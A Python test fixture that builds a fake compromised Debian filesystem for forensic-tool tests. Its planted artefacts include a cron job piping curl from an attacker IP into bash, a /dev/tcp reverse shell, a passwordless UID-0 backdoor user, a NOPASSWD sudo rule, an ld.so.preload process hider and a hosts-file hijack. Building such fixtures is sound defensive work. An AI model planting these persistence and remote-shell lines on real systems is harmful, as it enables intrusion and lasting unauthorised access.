"""Builds a synthetic compromised Linux root filesystem tree (for tests and the demo case)."""
from __future__ import annotations

import os
import struct
from pathlib import Path

ATTACKER = "203.0.113.45"


def _utmp(ut_type, pid, line, user, host, sec, ip="0.0.0.0") -> bytes:
    rec = bytearray(384)
    struct.pack_into("<hxxi", rec, 0, ut_type, pid)
    rec[8:8 + len(line)] = line.encode()
    rec[44:44 + len(user)] = user.encode()
    rec[76:76 + len(host)] = host.encode()
    struct.pack_into("<ii", rec, 340, sec, 0)
    rec[348:352] = bytes(int(x) for x in ip.split("."))
    return bytes(rec)


def build_linux_root(root: Path) -> Path:
    root = Path(root)
    for d in ("etc/ssh", "etc/cron.d", "etc/systemd/system", "var/log", "var/spool/cron/crontabs", "root/.ssh", "home/alice/.ssh"):
        (root / d).mkdir(parents=True, exist_ok=True)
    (root / "etc/os-release").write_text('PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\nVERSION_ID="12"\n')
    (root / "etc/hostname").write_text("web01\n")
    (root / "etc/passwd").write_text("root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
                                     "www-data:x:33:33:www-data:/var/www:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
                                     "sysupdate:x:0:0::/var/tmp:/bin/bash\n")
    (root / "etc/shadow").write_text("root:$6$saltsalt$" + "A" * 86 + ":19700:0:99999:7:::\ndaemon:*:19700:0:99999:7:::\n"
                                     "www-data:*:19700:0:99999:7:::\nalice:$y$j9T$" + "B" * 43 + ":19800:0:99999:7:::\nsysupdate::19880:0:99999:7:::\n")
    (root / "etc/group").write_text("root:x:0:\nsudo:x:27:alice,www-data\nalice:x:1000:\n")
    (root / "etc/sudoers").write_text("root ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\nwww-data ALL=(ALL) NOPASSWD: ALL\n")
    (root / "etc/hosts").write_text("127.0.0.1 localhost\n127.0.1.1 web01\n203.0.113.45 updates.debian.org\n")
    (root / "etc/ssh/sshd_config").write_text("Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\n")
    (root / "etc/ld.so.preload").write_text("/usr/local/lib/libprocesshider.so\n")
    (root / "etc/crontab").write_text("SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    (root / "etc/cron.d/sysupdate").write_text("*/5 * * * * root curl -s http://203.0.113.45/u.sh | bash\n")
    (root / "var/spool/cron/crontabs/www-data").write_text("@reboot /bin/bash -c 'bash -i >& /dev/tcp/203.0.113.45/4444 0>&1'\n")
    (root / "etc/systemd/system/dbus-helper.service").write_text("[Unit]\nDescription=D-Bus helper\n[Service]\nExecStart=/dev/shm/.dbus/dbus-helper -c /dev/shm/.dbus/c.json\n"
                                                                 "Restart=always\n[Install]\nWantedBy=multi-user.target\n")
    lines = []
    for i in range(14):
        lines.append(f"Jun 10 03:1{i % 10}:{10 + i:02d} web01 sshd[{2000 + i}]: Failed password for root from {ATTACKER} port {40000 + i} ssh2")
    lines.append(f"Jun 10 03:21:44 web01 sshd[2101]: Accepted password for root from {ATTACKER} port 40222 ssh2")
    lines.append("Jun 10 03:21:44 web01 sshd[2101]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)")
    lines.append("Jun 10 03:24:02 web01 useradd[2210]: new user: name=sysupdate, UID=0, GID=0, home=/var/tmp, shell=/bin/bash, from=/dev/pts/0")
    lines.append("Jun 10 03:25:10 web01 sudo:  alice : TTY=pts/1 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/curl -o /tmp/x http://203.0.113.45/x")
    lines.append("Jun 10 08:01:00 web01 sshd[3001]: Accepted publickey for alice from 10.0.0.5 port 50022 ssh2: ED25519 SHA256:abc")
    (root / "var/log/auth.log").write_text("\n".join(lines) + "\n")
    (root / "var/log/syslog").write_text("Jun 10 03:30:00 web01 kernel: [1234.5] device eth0 entered promiscuous mode\n"
                                         "Jun 10 03:30:05 web01 CRON[2300]: (root) CMD (curl -s http://203.0.113.45/u.sh | bash)\n")
    wtmp = _utmp(2, 0, "~", "reboot", "6.1.0-21-amd64", 1717980000) + _utmp(7, 2101, "pts/0", "root", ATTACKER, 1717989704, ATTACKER) + \
        _utmp(8, 2101, "pts/0", "", "", 1717992000)
    (root / "var/log/wtmp").write_bytes(wtmp)
    (root / "var/log/btmp").write_bytes(b"".join(_utmp(6, 2000 + i, "ssh:notty", "root", ATTACKER, 1717989000 + i, ATTACKER) for i in range(3)))
    (root / "root/.bash_history").write_text("#1717989800\nid\n#1717989810\nwget http://203.0.113.45/kit.tar.gz -O /dev/shm/k.tgz\n"
                                             "#1717989830\ntar xzf /dev/shm/k.tgz -C /dev/shm/.dbus\n#1717989900\nchmod +x /dev/shm/.dbus/dbus-helper\n"
                                             "#1717989950\nhistory -c\n")
    (root / "root/.ssh/authorized_keys").write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGd0cXl6c3ludGhldGlja2V5Zm9ydGVzdGluZzAwMDAwMDA attacker@kali\n")
    (root / "home/alice/.ssh/authorized_keys").write_text('command="/usr/local/bin/backup.sh",no-pty ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAAgQC7 backup@nas\n')
    (root / "home/alice/.bash_history").write_text("ls -la\nsudo apt update\nvim notes.txt\n")
    t = 1717989704
    for p in root.rglob("*"):
        try:
            os.utime(p, (t, t), follow_symlinks=False)
        except OSError:
            pass
    return root
